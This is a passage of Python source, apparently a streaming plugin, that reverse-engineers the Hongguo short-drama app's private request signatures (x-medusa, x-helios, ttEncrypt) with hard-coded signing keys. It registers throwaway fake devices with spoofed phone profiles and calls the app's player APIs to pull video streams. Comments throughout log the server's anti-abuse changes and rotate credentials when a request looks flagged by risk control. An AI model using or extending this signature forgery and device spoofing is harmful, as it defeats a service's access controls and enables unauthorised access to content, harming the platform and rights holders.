        return bytes([key[-1]]) + bytes(out)


# ---------------- xmxor / keyHash ----------------
def _p114__v5_xmxor(data: bytes, key: bytes) -> bytes:
    n = len(data)
    encoded = bytearray(n)
    for i in range(n):
        at = (i * 4) & 28
        d0 = key[at] & 0xFF
        d1 = key[at + 1] & 0xFF
        d2 = _p114__v5_rotl8(data[i] & 0xFF) + d0
        d2 = (~d2) ^ d1
        d2 = _p114__v5_rotl8_3(d2 & 0xFF)
        d2 = (d2 + d1) & 255
        d2 = (d2 ^ d0) & 255
        encoded[n - i - 1] = (~d2) & 255
    last = (encoded[-1] ^ encoded[-2]) & 255
    first = encoded[0] & 0xFF
    encoded[0] = ((~last) + first) & 255
    encoded[1] = ((encoded[0] ^ encoded[-1] ^ 254) + encoded[1]) & 255
    encoded[2] = (encoded[2] + (((last - first) ^ _p114__v5_rotl8_3(encoded[1] & 0xFF)) ^ 2)) & 255
    for i in range(n - 4):
        temp = _p114__v5_rotl8_3(encoded[i + 2] & 0xFF) ^ encoded[i + 1] ^ (i + 3)
        encoded[i + 3] = ((~temp) + encoded[i + 3]) & 255
    encoded[-1] = (encoded[-1] ^ encoded[-2]) & 255
    total = sum(encoded[i + 1] & 0xFF for i in range(n - 1))
    encoded[0] = ((encoded[0] ^ encoded[1]) + total) & 255
    return bytes(encoded)


def _p114__v5_key_hash(sign_key: bytes, random: int):
    h = _p114__v5_sm3(sign_key + _p114__v5_le32(random) + sign_key)
    d1 = (random >> 16) & 255
    d2 = (((d1 << 11) | (random >> 24)) ^ (d1 >> 5) ^ d1)
    d2 = ~d2
    return h, _p114__v5_le32(d2)


# ---------------- v5 medusa / helios / branch ----------------
_p114__v5_V5_MAGIC = bytes.fromhex("2d4b4fca49750d433fb5ae2c226dcc56")
_p114__v5_V5_LICENSE = "646637794"
_p114__v5_V5_SIGN_KEY = bytes.fromhex("b23c2a470a20d105dc3f8c4438f8272ed46d6c89ffdcdedd5108698d26e9489d")

# 进程级随机（与 pure-sign.js 一致：模块加载时生成一次）
_p114__v5_PROCESS_NONCE = base64.urlsafe_b64encode(os.urandom(18)).decode().rstrip("=")
_p114__v5_PROCESS_STARTED = int(time.time() * 1000)


def _p114__v5_rnd_int32():
    return int.from_bytes(os.urandom(4), "big")


def _p114__v5_medusa_v5(url: str, body: bytes | None, khronos: int, who: dict) -> str:
    body_md5 = _p114__v5_md5(body) if body else bytes(16)
    qpos = url.find("?")
    query = url[qpos + 1:] if qpos >= 0 else ""
    query_bytes = query.encode("utf-8")
    query_sm3 = _p114__v5_sm3(query_bytes)
    ts = _p114__v5_le32(khronos)
    f13 = _p114__v5_hash_f13v5(query_sm3, body_md5, ts, khronos)

    version = who["version_name"]
    device_info = _p114__v5_proto([
        [1, 1, "sint"], [2, 2, "sint"], [3, "8662"], [4, who["device_id"]],
        [5, _p114__v5_PROCESS_NONCE], [6, "!noperm!"], [12, "Asia/Shanghai,8"], [13, "zh_CN"],
        [22, who["os_version"]], [25, _p114__v5_PROCESS_STARTED, "sint"],
        [30, who["device_type"]], [31, "HONOR"], [32, who["device_type"]], [34, "HONOR"],
    ])
    env = _p114__v5_proto([
        [6, "v04.10.03.04-bugfix"], [8, who["channel"]],
        [12, device_info, "message"], [14, version],
    ])
    message = _p114__v5_proto([
        [1, _p114__v5_V5_MAGIC, "bytes"], [2, 5, "sint"], [3, _p114__v5_rnd_int32(), "sint"],
        [4, "8662"], [5, who["device_id"]], [6, _p114__v5_V5_LICENSE],
        [7, version], [8, "v04.10.03-ml-android"], [9, 0x040A0300, "sint"],
        [10, bytes(8), "bytes"], [12, khronos, "sint"], [13, f13, "bytes"],
        [14, query_sm3[:6], "bytes"],
        [15, _p114__v5_proto([[1, 1, "sint"], [2, 1, "sint"], [3, 1, "sint"], [5, 1, "sint"]]), "message"],
        # 2026-11-23 上游把 v5 medusa 明文 wire field 21 由 377 改为 312；
        # 继续用 377 会被服务端判为无效签名并回 200/0B（本次失效根因）。
        [17, khronos, "sint"], [20, "none"], [21, 312, "sint"], [23, env, "message"],
        [24, '{"cmr":16777216,"cmr2":16777216,"un_h":11,"vpn":0,"kd":0,"dyn":"","do":1,"tk":true}'],
    ])

    nonce = _p114__v5_rnd_int32()
    hash_, seed = _p114__v5_key_hash(_p114__v5_V5_SIGN_KEY, nonce)
    transformed = bytearray(_p114__v5_xmxor(message, hash_))
    transformed = bytearray(8) + transformed
    transformed.reverse()
    for i in range(len(transformed)):
        transformed[i] = (transformed[i] ^ seed[(~i) & 3]) & 0xFF
    check = (((query_sm3[0] & 63) << 14) | 0x18000001 | ((f13[0] & 63) << 8)) & _p114__v5_U32
    xm_rand = _p114__v5_rnd_int32()
    packed = (bytes([0xCA]) + _p114__v5_le32(xm_rand) + _p114__v5_le32(check) + bytes(transformed)
              + bytes([(nonce >> 16) & 255, (nonce >> 24) & 255]))
    encrypted = _p114__v5_AesV3(_p114__v5_md5(_p114__v5_V5_SIGN_KEY[:16]), khronos).encrypt(
        packed, _p114__v5_md5(_p114__v5_V5_SIGN_KEY[16:32]))
    prefix = bytearray(_p114__v5_le32(5) + _p114__v5_V5_MAGIC)
    ts_le = _p114__v5_le32(khronos)
    for i in range(len(prefix)):
        prefix[i] ^= ts_le[i & 3]
    return base64.b64encode(
        bytes(prefix) + bytes([nonce & 255, (nonce >> 8) & 255, 0, 1]) + encrypted
    ).decode("ascii")


def _p114__v5_helios_v5(khronos: int) -> str:
    random = _p114__v5_rnd_int32()
    digest = _p114__v5_md5(_p114__v5_le32(random) + b"8662")
    hex_ascii = digest.hex().encode("ascii")
    words = [int.from_bytes(hex_ascii[i * 8:i * 8 + 8], "little") for i in range(4)]
    queue = deque([words[2], words[3]])
    b0 = words[0]
    b8 = words[1]
    table = [0] * 35
    table[0] = words[0]
    for i in range(34):
        x8 = (_p114__v5_rotr64(b8, 8) + b0) & _p114__v5_M64
        x8 ^= i
        queue.append(x8)
        x8 ^= _p114__v5_rotr64(b0, 61)
        table[i + 1] = x8
        b0 = x8
        b8 = queue.popleft()
    text = ("%d-%s-8662" % (khronos, _p114__v5_V5_LICENSE)).encode("utf-8")
    pad_len = ((len(text) + 1 + 15) // 16) * 16
    pad = bytearray([(16 - (len(text) % 16)) & 0xFF]) * pad_len
    pad[:len(text)] = text
    output = []
    for at in range(0, len(pad), 16):
        a = int.from_bytes(pad[at:at + 8], "little")
        b = int.from_bytes(pad[at + 8:at + 16], "little")
        for i in range(34):
            b = table[i] ^ ((a + _p114__v5_rotr64(b, 8)) & _p114__v5_M64)
            a = b ^ _p114__v5_rotr64(a, 61)
        output.append(a.to_bytes(8, "little") + b.to_bytes(8, "little"))
    return base64.b64encode(_p114__v5_le32(random) + b"".join(output)).decode("ascii")


def _p114__v5_branch_v5(query_str: str, body: bytes | None, khronos: int) -> int:
    body_md5 = _p114__v5_md5(body) if body else bytes(16)
    q = _p114__v5_sm3(query_str.encode("utf-8"))
    iv = _p114__v5_get_iv(_p114__v5_get_iv(_p114__v5_get_iv(0x20230928, q), body_md5), _p114__v5_le32(khronos))
    return 0 if (iv & 15) == 12 else 1


def _p114__v5_encode_v5_query(values: dict) -> str:
    parts = []
    for k, v in values.items():
        parts.append(quote(str(k), safe="*-._~") + "=" + quote(str(v), safe="*-._~"))
    return "&".join(parts)


def _p114__v5_sign_playback_v5(base: str, values: dict, body: bytes | None, now_ms: int):
    ts = now_ms // 1000
    for offset in range(1024):
        ticket = now_ms + offset
        qv = dict(values)
        qv["_rticket"] = str(ticket)
        query = _p114__v5_encode_v5_query(qv)
        if _p114__v5_branch_v5(query, body, ts) != 0:
            continue
        url = base + "?" + query
        headers = {
            "x-khronos": str(ts),
            "x-helios": _p114__v5_helios_v5(ts),
            "x-medusa": _p114__v5_medusa_v5(url, body, ts, values),
        }
        if body:
            headers["Content-Type"] = "application/json; charset=utf-8"
            headers["x-ss-stub"] = _p114__v5_md5(body).hex().upper()
        return url, headers
    raise RuntimeError("无法生成播放签名")


# ---------- from ttreg.py ----------
# -*- coding: utf-8 -*-
"""红果匿名播放设备注册（ttEncrypt 加密），移植自 playback-device.js。

协议：
  body = 746305100000(6B) + random(32B) + AES-128-CBC(sha512(gzip)+gzip)
  key/iv = sha512(sha512(random) + KDF_SALT) 前 32 字节（PKCS7 填充）
"""

_p114__v5_KDF_SALT = bytes.fromhex(
    "4dd4c2e6b83162090e52b3c7a6733ba41cb2462b829ab58a196b39db57177524"
    "f49baf7f08e8d68d26a72e37c1a95a2f1f05a51892aef2949732b62a38aadd58")

_p114__v5_REGISTER_URL = ("https://log5-applog-lf.fqnovel.com/service/2/device_register/"
                "?tt_data=a&cronet_version=8d40f833_2026-03-03&ttnet_version=4.2.243.31-douyin"
                "&use_store_region_cookie=1")
_p114__v5_REGISTER_UA = ("com.phoenix.read/72232 (Linux; U; Android 16; zh_CN; 25053RT47C; "
               "Build/BP2A.250605.031.A3)")


def _p114__v5__pkcs7(data: bytes) -> bytes:
    n = 16 - (len(data) % 16)
    return data + bytes([n]) * n


def _p114__v5__aes_cbc_encrypt(key: bytes, iv: bytes, data: bytes) -> bytes:
    """标准 AES-128-CBC + PKCS7。优先 cryptography，回落 pycryptodome，最后纯 Python。"""
    data = _p114__v5__pkcs7(data)
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        enc = Cipher(algorithms.AES(key), modes.CBC(iv)).encryptor()
        return enc.update(data) + enc.finalize()
    except Exception:
        pass
    try:
        from Crypto.Cipher import AES
        return AES.new(key, AES.MODE_CBC, iv).encrypt(data)
    except Exception:
        pass
    # 纯 Python：标准 AES-128 兜底（TVBox 壳无第三方库时），用文件内已内联的实现
    return _p114__v5_std_aes_cbc_encrypt(key, iv, data)


def _p114__v5__seal(compressed: bytes, random: bytes) -> bytes:
    """ttEncrypt 封装：magic6 + random32 + AES-CBC-PKCS7(sha512(compressed)+compressed)。"""
    derived = hashlib.sha512(
        hashlib.sha512(random).digest() + _p114__v5_KDF_SALT).digest()
    plaintext = hashlib.sha512(compressed).digest() + compressed
    return bytes.fromhex("746305100000") + random + _p114__v5__aes_cbc_encrypt(derived[:16], derived[16:32], plaintext)


def _p114__v5_build_body(now: int, cdid: str, random: bytes | None = None) -> bytes:
    header = {
        "display_name": "红果免费短剧", "update_version_code": 73932, "manifest_version_code": 73932,
        "app_version_minor": "7.3.9.32", "aid": 8662, "channel": "update_64", "package": "com.phoenix.read",
        "app_version": "7.3.9.32", "version_code": 73932, "sdk_version": "3.7.0-rc.34-fanqie-xiaoshuo",
        "sdk_target_version": 29, "git_hash": "3a88f4e", "os": "Android", "os_version": "16", "os_api": 36,
        "device_model": "25053RT47C", "device_brand": "Redmi", "device_manufacturer": "Redmi",
        "cpu_abi": "arm64-v8a", "release_build": "b5e187f", "density_dpi": 520, "display_density": "mdpi",
        "resolution": "1280x2772", "language": "zh", "timezone": 8, "access": "wifi", "not_request_sender": 0,
        "carrier": "CHINA MOBILE", "mcc_mnc": "46000", "rom": "eng.root.20231116.160340",
        "rom_version": "W528JS release-keys", "cdid": cdid,
        "sig_hash": "56a962410c494bbaf0b58dba20cae56f", "openudid": os.urandom(8).hex(),
        "clientudid": str(uuid.uuid4()), "ipv6_list": [], "region": "CN", "tz_name": "Asia/Shanghai",
        "tz_offset": 28800, "sim_region": "cn", "sim_serial_number": [], "oaid_may_support": False,
        "req_id": str(uuid.uuid4()), "device_platform": "android",
        "custom": {"account_region_src": "fallback", "account_region": "cn", "host_bit": 64,
                   "dragon_device_type": "phone"},
        "pre_installed_channel": "",
        "apk_first_install_time": now, "is_system_app": 0, "sdk_flavor": "china", "guest_mode": 0,
    }
    payload = {"magic_tag": "ss_app_log", "header": header, "_gen_time": now}
    compressed = gzip.compress(
        json.dumps(payload, ensure_ascii=False, separators=(",", ":")).encode("utf-8"),
        mtime=0)
    random = random if random is not None else os.urandom(32)
    return _p114__v5__seal(compressed, random)


def _p114__v5_build_headers(body: bytes, now: int) -> dict:
    return {
        "User-Agent": _p114__v5_REGISTER_UA,
        "Accept": "application/json",
        "Content-Type": "application/octet-stream;tt-data=a",
        "log-encode-type": "gzip",
        "x-ss-dp": "8662",
        "x-ss-req-ticket": str(now),
        "x-vc-bdturing-sdk-version": "4.0.3.cn",
        "lc": "101",
        "sdk-version": "2",
        "passport-sdk-version": "5051452",
        "x-neptune": "-8|50:51:59:30:40:47:49:39",
        "x-ss-stub": hashlib.md5(body).hexdigest().upper(),
    }


def _p114__v5_response_id(response: dict, name: str) -> str:
    value = response.get(name + "_str")
    if value in (None, ""):
        value = response.get(name)
    if isinstance(value, bool):
        return ""
    if isinstance(value, int):
        return str(value) if value > 0 else ""
    if isinstance(value, str):
        return value if value.isdigit() and any(c != "0" for c in value) and len(value) <= 30 else ""
    return ""


def _p114__v5_parse_response(resp_bytes: bytes, status: int) -> dict:
    if status != 200:
        raise RuntimeError("HTTP %d" % status)
    try:
        j = json.loads(resp_bytes.decode("utf-8"))
    except Exception:
        raise RuntimeError("无效的注册响应(JSON)")
    did = _p114__v5_response_id(j, "device_id")
    iid = _p114__v5_response_id(j, "install_id")
    code = int(j.get("code", j.get("Code", 0)) or 0)
    if not did or not iid or code != 0:
        raise RuntimeError("无效的注册响应")
    return {"device_id": did, "iid": iid, "cdid": j.get("cdid", "")}




# ===== v5 取流入口（a 域名 player/v1 + v5 签名 + ttEncrypt 注册） =====
_p114__V5_STATUS = {"cooldown_until": 0.0, "fail_streak": 0}
_p114__V5_COOLDOWN_SECONDS = 180.0   # v5 失败后冷却 3 分钟再自动重探
_p114__V5_FAIL_STREAK_LIMIT = 2

_p114__V5_PLAYER_API = ("https://api5-normal-sinfonlinea.fqnovel.com"
                  "/novel/player/multi_video_model/player/v1")
_p114__V5_PLAYER_UA = ("com.phoenix.read/73932 (Linux; U; Android 12; zh_CN_#Hans; "
                 "PGT-AN10; Build/V417IR;tt-ok/3.12.13.20)")
_p114__V5_PLAYER_DEVICE = {
    "aid": "8662", "app_name": "novelread", "version_code": "74332",
    "version_name": "7.4.3.32", "channel": "vivo_8662_64",
    "device_platform": "android", "device_type": "PGT-AN10",
    "os_version": "12", "update_version_code": "74332",
}


def _p114__v5_register_identity() -> dict:
    """ttEncrypt 加密注册匿名设备，返回 device_id / iid / cdid。失败抛异常。"""
    now = int(time.time() * 1000)
    cdid = str(uuid.uuid4())
    body = _p114__v5_build_body(now, cdid)
    headers = _p114__v5_build_headers(body, now)
    resp = requests.post(_p114__v5_REGISTER_URL, data=body, headers=headers, timeout=12)
    return _p114__v5_parse_response(resp.content, resp.status_code)


def _p114__v5_request_model(video_id: str) -> dict:
    """用 v5 链路取单个分集 model，返回 {'video_model': <映射>}。

    每次取流注册全新匿名身份（一次性）；POST gzip body + v5 medusa/helios 签名；
    响应从 data.1004[vid].video_model 提取（1004 缺失退回 data[vid]）。
    """
    vid = _text(video_id)
    if not vid.isdigit():
        raise HongguoPluginError("分集编号无效")
    identity = _p114__v5_register_identity()
    payload = {
        "biz_param": {
            "detail_page_version": 0, "device_level": 1,
            "disable_digg_stat": False, "disable_video_relate_book": False,
            "need_all_video_definition": True, "need_mp4_align": False,
            "use_os_player": False, "use_server_dns": False, "video_platform": 1024,
        },
        "mixed_video_id_map": {"1004": [vid]},
        "dr_scene": "player",
    }
    try:
        body = gzip.compress(
            json.dumps(payload, ensure_ascii=False, separators=(",", ":")).encode("utf-8"),
            mtime=0)
    except TypeError:  # 老版本 Python gzip 无 mtime 参数
        body = gzip.compress(
            json.dumps(payload, ensure_ascii=False, separators=(",", ":")).encode("utf-8"))
    values = dict(_p114__V5_PLAYER_DEVICE)
    values.update({"iid": identity["iid"], "cdid": identity["cdid"],
                   "device_id": identity["device_id"]})
    url, sign_headers = _p114__v5_sign_playback_v5(_p114__V5_PLAYER_API, values, body, int(time.time() * 1000))
    headers = {
        "User-Agent": _p114__V5_PLAYER_UA,
        "Accept": "application/json",
        "Content-Encoding": "gzip",
        "x-ss-dp": "8662",
        "sdk-version": "2",
        "passport-sdk-version": "5051452",
    }
    headers.update(sign_headers)
    resp = requests.post(url, data=body, headers=headers, timeout=20, allow_redirects=False)
    if resp.status_code != 200:
        raise HongguoPluginError("App 接口 HTTP %d" % resp.status_code)
    text = resp.text
    if not text.strip():
        raise HongguoPluginError("App 接口未返回 data（HTTP 200 空响应，原因尚未确认）")
    try:
        j = json.loads(text)
    except Exception as exc:
        raise HongguoPluginError("上游响应不是 JSON") from exc
    code = int(j.get("Code", j.get("code", 0)) or 0)
    data = j.get("data")
    if code != 0 or not isinstance(data, Mapping) or not data:
        raise HongguoPluginError("播放接口未返回 data（code=%s）" % code)
    entries = data.get("1004")
    if not isinstance(entries, Mapping):
        entries = data
    entry = entries.get(vid)
    if not isinstance(entry, Mapping):
        for value in entries.values():
            if isinstance(value, Mapping) and value.get("video_model") is not None:
                entry = value
                break
    if isinstance(entry, Mapping) and entry.get("video_model") is not None:
        raw = entry.get("video_model")
        if isinstance(raw, str):
            try:
                raw = json.loads(raw)
            except ValueError as exc:
                raise HongguoPluginError("v5 video_model JSON 无效") from exc
        if not isinstance(raw, Mapping):
            raise HongguoPluginError("v5 video_model 为空")
        return {"video_model": dict(raw)}
    if data.get("video_model") is not None:
        return {"video_model": dict(data["video_model"])}
    raise HongguoPluginError("播放接口未返回所选分集")


# ---- 2026-11-23 起唯一可用形态：preload（reading.snssdk.com + 7.4.5.32 参数集）----
# 上游失效根因：v5 medusa 明文 wire field 21 由 377 改为 312（全局已改），
# 且播放请求必须配套官方 7.4.5.32 客户端参数集 + /multi_video_model/preload/v1
# （dr_scene=preload / device_level=2）。旧的 player/v1 形态回 200 空体，保留兜底。
_p114__V5_PRELOAD_API = "https://reading.snssdk.com/novel/player/multi_video_model/preload/v1"
_p114__V5_PRELOAD_UA = "okhttp/4.12.0"   # 官方 App 预加载请求用系统默认 UA
_p114__V5_PRELOAD_DEVICE = {
    "aid": "8662", "app_name": "novelread",
    "version_code": "74532", "version_name": "7.4.5.32",
    "update_version_code": "74532", "manifest_version_code": "74532",
    "os": "android", "ssmix": "a", "channel": "update_64",
    "device_platform": "android", "device_type": "25053RT47C",
    "device_brand": "Redmi", "os_version": "16", "os_api": "36",
    "ac": "wifi", "language": "zh", "host_abi": "arm64-v8a",
}


def _p114__v5_preload_model(video_id: str) -> dict:
    """preload 形态取单个分集 model，返回归一化的 {'video_model': <映射>}。"""
    vid = _text(video_id)
    if not vid.isdigit():
        raise HongguoPluginError("分集编号无效")
    identity = _p114__v5_register_identity()
    payload = {
        "biz_param": {
            "detail_page_version": 0, "device_level": 2,
            "disable_digg_stat": False, "disable_video_relate_book": False,
            "need_all_video_definition": True, "need_mp4_align": False,
            "use_os_player": False, "use_server_dns": False, "video_platform": 1024,
        },
        "mixed_video_id_map": {"1004": [vid]},
        "dr_scene": "preload",
    }
    try:
        body = gzip.compress(
            json.dumps(payload, ensure_ascii=False, separators=(",", ":")).encode("utf-8"),
            mtime=0)
    except TypeError:
        body = gzip.compress(
            json.dumps(payload, ensure_ascii=False, separators=(",", ":")).encode("utf-8"))
    values = dict(_p114__V5_PRELOAD_DEVICE)
    values.update({"iid": identity["iid"], "cdid": identity["cdid"],
                   "device_id": identity["device_id"]})
    url, sign_headers = _p114__v5_sign_playback_v5(_p114__V5_PRELOAD_API, values, body, int(time.time() * 1000))
    headers = {
        "User-Agent": _p114__V5_PRELOAD_UA,
        "Accept": "application/json",
        "Content-Encoding": "gzip",
    }
    headers.update(sign_headers)
    resp = requests.post(url, data=body, headers=headers, timeout=20, allow_redirects=False)
    if resp.status_code != 200:
        raise HongguoPluginError("preload 接口 HTTP %d" % resp.status_code)
    text = resp.text
    if not text.strip():
        raise HongguoPluginError("preload 接口未返回 data（HTTP 200 空响应）")
    try:
        j = json.loads(text)
    except Exception as exc:
        raise HongguoPluginError("preload 响应不是 JSON") from exc
    code = int(j.get("Code", j.get("code", 0)) or 0)
    data = j.get("data")
    if code != 0 or not isinstance(data, Mapping) or not data:
        raise HongguoPluginError("preload 播放接口未返回 data（code=%s）" % code)
    rows = data.get("video_model_data")
    if not isinstance(rows, Mapping):
        rows = data
    entry = rows.get(vid)
    if not isinstance(entry, Mapping):
        entry = next((v for v in rows.values()
                      if isinstance(v, Mapping) and v.get("video_model") is not None), None)
    if not isinstance(entry, Mapping) or entry.get("video_model") is None:
        raise HongguoPluginError("preload 播放接口未返回所选分集")
    raw = entry.get("video_model")
    if isinstance(raw, str):
        try:
            raw = json.loads(raw)
        except ValueError as exc:
            raise HongguoPluginError("preload video_model JSON 无效") from exc
    if not isinstance(raw, Mapping):
        raise HongguoPluginError("preload video_model 为空")
    return {"video_model": dict(raw)}


# 2026-11-24 傍晚起新形态：novel/player/video_model/v1/ + body 顶层 video_id。
# preload/player/video_tab 全部回 200 空体，只有此形态放行；body 顶层必须带
# video_id，否则 100001「video_id invalid」。响应 data.video_model 为 JSON 字符串。
_p114__V5_VM_API = "https://api5-normal-sinfonlinea.fqnovel.com/novel/player/video_model/v1/"
_p114__V5_VM_UA = ("com.phoenix.read/74532 (Linux; U; Android 16; zh_CN_#Hans; "
                  "25053RT47C; Build/BP2A;tt-ok/3.12.13.20)")


def _p114__v5_vm_model(video_id: str) -> dict:
    """video_model/v1 形态取分集 model（body 顶层带 video_id）。"""
    vid = _text(video_id)
    if not vid.isdigit():
        raise HongguoPluginError("分集编号无效")
    identity = _p114__v5_register_identity()
    payload = {
        "biz_param": {
            "detail_page_version": 0, "device_level": 1,
            "disable_digg_stat": False, "disable_video_relate_book": False,
            "need_all_video_definition": True, "need_mp4_align": False,
            "use_os_player": False, "use_server_dns": False, "video_platform": 1024,
        },
        "mixed_video_id_map": {"1004": [vid]},
        "video_id": vid,
        "dr_scene": "player",
    }
    try:
        body = gzip.compress(json.dumps(payload, ensure_ascii=False, separators=(",", ":")).encode("utf-8"), mtime=0)
    except TypeError:
        body = gzip.compress(json.dumps(payload, ensure_ascii=False, separators=(",", ":")).encode("utf-8"))
    values = dict(_p114__V5_PRELOAD_DEVICE)
    values.update({"iid": identity["iid"], "device_id": identity["device_id"]})
    if identity.get("cdid"):
        values["cdid"] = identity["cdid"]
    url, sign_headers = _p114__v5_sign_playback_v5(_p114__V5_VM_API, values, body, int(time.time() * 1000))
    headers = {"User-Agent": _p114__V5_VM_UA, "Accept": "application/json", "Content-Encoding": "gzip"}
    headers.update(sign_headers)
    resp = requests.post(url, data=body, headers=headers, timeout=20, allow_redirects=False)
    if resp.status_code != 200:
        raise HongguoPluginError("video_model 接口 HTTP %d" % resp.status_code)
    text = resp.text
    if not text.strip():
        raise HongguoPluginError("video_model 接口空响应")
    try:
        j = json.loads(text)
    except Exception as exc:
        raise HongguoPluginError("video_model 响应不是 JSON") from exc
    code = int(j.get("Code", j.get("code", j.get("BaseResp", {}).get("StatusCode", 0))) or 0)
    if code != 0:
        raise HongguoPluginError("video_model 错误码 %s" % code)
    data = j.get("data")
    if not isinstance(data, Mapping):
        raise HongguoPluginError("video_model 未返回 data")
    raw = data.get("video_model")
    if isinstance(raw, str):
        try:
            raw = json.loads(raw)
        except ValueError as exc:
            raise HongguoPluginError("video_model JSON 无效") from exc
    if not isinstance(raw, Mapping):
        raise HongguoPluginError("video_model 为空")
    return {"video_model": dict(raw)}


def _p114__v5_video_model(video_id: str) -> dict:
    """归一成下游可直接消费的播放模型 dict。形态：video_model/v1 → preload → player。"""
    last_err: BaseException | None = None
    for fetch in (_p114__v5_vm_model, _xs_fix_vm_entry, _p114__v5_preload_model, _p114__v5_request_model):
        try:
            entry = fetch(video_id)
            raw = entry.get("video_model")
            if isinstance(raw, str):
                raw = json.loads(raw)
            if isinstance(raw, Mapping) and raw:
                return dict(raw)
        except Exception as err:
            last_err = err
    raise HongguoPluginError("v5 video_model 全形态失败") from last_err


def _p114_preload_first(video_id: str, deadline: float | None = None):
    """尝试 v5 新链路（video_model/v1 优先、preload 兜底）；失败返回 None 让原有逻辑继续。
    短重试抗偶发抖动。"""
    import time as _t
    for _i in range(3):
        if deadline is not None and _t.time() > deadline:
            break
        for fetch in (_p114__v5_vm_model, _xs_fix_vm_entry, _p114__v5_preload_model):
            try:
                entry = fetch(video_id)
                raw = entry.get("video_model")
                if isinstance(raw, str):
                    raw = json.loads(raw)
                if isinstance(raw, Mapping) and raw:
                    return dict(raw)
            except Exception:
                continue
    return None


def _video_model(video_id: str, config: Mapping[str, Any], deadline: float | None = None) -> dict[str, Any]:
    global _WEB_DIRECT_UNTIL
    # 2026-11-23 起唯一可用链路：先试 v5 preload，拿到就直返；失败走下方原有逻辑。
    try:
        _new_model = _p114_preload_first(video_id, deadline)
        if _new_model is not None:
            return _new_model
    except Exception:
        pass
    # 取流口确认下线后 10 分钟内直接走官网直链, 不用每集都白试一遍接口。
    if time.time() < _WEB_DIRECT_UNTIL:
        fallback = _hg_web_model(video_id, deadline)
        if fallback is not None:
            return fallback
    devices = _device_config(config)
    params = {
        # 11 月上旬上游认 iid=1, 11-17 起反过来只认已注册的真实 install_id;
        # 这里保留 iid=1 给六神/裸请求用, 海阔候选会覆盖成注册号。
        "iid": "1",
        _DID_KEY: devices[_DID_KEY],
        "ac": "wifi",
        "channel": "update_64",
        "aid": "8662",
        "app_name": "novelread",
        "version_code": "74232",
        "version_name": "7.4.2.32",
        "device_platform": "android",
        "os": "android",
        "ssmix": "a",
        "device_type": "25053RT47C",
        "device_brand": "Redmi",
        "language": "zh",
        "os_api": "36",
        "os_version": "16",
        "manifest_version_code": "74232",
        "resolution": "1280*2772",
        "dpi": "520",
        "update_version_code": "74232",
        "host_abi": "arm64-v8a",
        "dragon_device_type": "phone",
        "pv_player": "74232",
        "compliance_status": "0",
        "need_personal_recommend": "1",
        "player_so_load": "1",
        "is_android_pad_screen": "0",
    }
    payload = {
        "biz_param": {
            "detail_page_version": 0,
            "device_level": 3,
            "disable_digg_stat": False,
            "need_all_video_definition": True,
            "need_mp4_align": False,
            "use_os_player": False,
            "use_server_dns": False,
            "video_platform": 1024,
        },
        "mixed_video_id_map": {"1004": [video_id]},
    }
    request_headers = {
        "User-Agent": APP_UA,
        "Accept": "application/json; charset=utf-8,application/x-protobuf",
        "Content-Type": "application/json; charset=UTF-8",
        "x-xs-from-web": "0",
        "x-ss-req-ticket": str(int(time.time() * 1000)),
        "x-tt-request-tag": "t=0;n=0",
        "sdk-version": "2",
        "passport-sdk-version": "50561",
        "x-vc-bdturing-sdk-version": "3.7.2.cn",
    }
    if devices.get("cookie"):
        request_headers["Cookie"] = devices["cookie"]
    body = json.dumps(payload, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    # 取流域名动态化: 逐个候选域名试, 谁通用谁(网络失败/数据为空都换下一个)
    last_err: Any = None
    for attempt in range(2):
        if deadline is not None and time.time() > deadline:
            break
        if attempt:
            # 自愈: 整轮失败可能是凭证被风控, 换新凭证再试一轮
            auto = _hg_device_reset()
            devices = {**devices, _DID_KEY: auto[_DID_KEY],
                       "install_id": auto["install_id"], "iid": auto["install_id"]}
            params = {**params, "iid": "1", _DID_KEY: auto[_DID_KEY]}
        for host in _hg_video_hosts():
            if deadline is not None and time.time() > deadline:
                break
            timeout = 12.0
            if deadline is not None:
                # 建会话有整体限时, 单次请求不能超预算, 否则取流接口会把 18s 上限拖穿。
                timeout = min(timeout, max(2.0, deadline - time.time()))
            # 2026-11-17 上游又改回去了: 播放请求必须带 x-medusa 等签名头,
            # 不带签名一律 200 空包(11 月上旬恰好相反)。候选顺序:
            #   1) 海阔(真 ladon/argus + medusa) —— 实测能拿到 5 档清晰度;
            #   2) 六神(占位 ladon/argus) —— 上游若放松还能用;
            #   3) 裸请求 —— 上游再翻一次也不用改代码。
            base_url = "https://" + host + VIDEO_MODEL_PATH
            plain_headers = {str(k): str(v) for k, v in request_headers.items()}
            candidates: list[tuple[str, dict[str, str], str]] = []
            try:
                # 海阔那套用真实 install_id + 7.1.3.32 参数, query 原样拼接不做编码。
                hiker_params = dict(params)
                hiker_params.update({
                    "iid": devices.get("install_id") or "",
                    _DID_KEY: devices[_DID_KEY],
                    "version_code": "71332",
                    "version_name": "7.1.3.32",
                    "manifest_version_code": "71332",
                    "update_version_code": "71332",
                    "pv_player": "71332",
                })
                hiker_query = _hiker_query(hiker_params)
                hiker_headers = {
                    "User-Agent": _HIKER_UA,
                    "Accept": "application/json; charset=utf-8,application/x-protobuf",
                    "Content-Type": "application/json",
                    "x-xs-from-web": "0",
                    "sdk-version": "2",
                }
                hiker_headers.update(_dm_sign_headers(
                    hiker_query,
                    body,
                    str(devices.get(_DID_KEY) or ""),
                    str(devices.get("install_id") or ""),
                ))
                medusa_ts = int(hiker_headers.get("x-khronos") or time.time())
                medusa_url, medusa_params = _get_params_encrypturl(base_url, hiker_params, devices)
                hiker_headers["x-medusa"] = _gen_medusa(
                    medusa_url, medusa_params, devices, payload, medusa_ts, "application/json"
                )
                candidates.append(("海阔+medusa", hiker_headers, base_url + "?" + hiker_query))
            except Exception as exc:
                last_err = exc
            try:
                signed_headers, signed_url = _core_sixgod(
                    base_url,
                    params,
                    devices,
                    payload,
                    request_headers,
                )
                candidates.append(("签名", signed_headers, signed_url))
            except Exception as exc:
                last_err = exc
            candidates.append(
                ("裸请求", plain_headers, base_url + "?" + _url_encode(params))
            )
            try:
                model: dict[str, Any] | None = None
                errors: list[str] = []
                all_empty = True
                for label, headers, url in candidates:
                    try:
                        response = requests.post(
                            url,
                            headers=headers,
                            data=body,
                            timeout=timeout,
                        )
                        if not response.content:
                            # 上游风控时会回 200 + 空包, 先明确报出来,
                            # 免得误判成 JSON 解析失败。
                            raise HongguoPluginError("空响应(疑似风控)")
                        all_empty = False
                        model = _video_model_parse(response, video_id)
                        break
                    except Exception as exc:
                        errors.append("%s: %s" % (label, exc))
                if model is None:
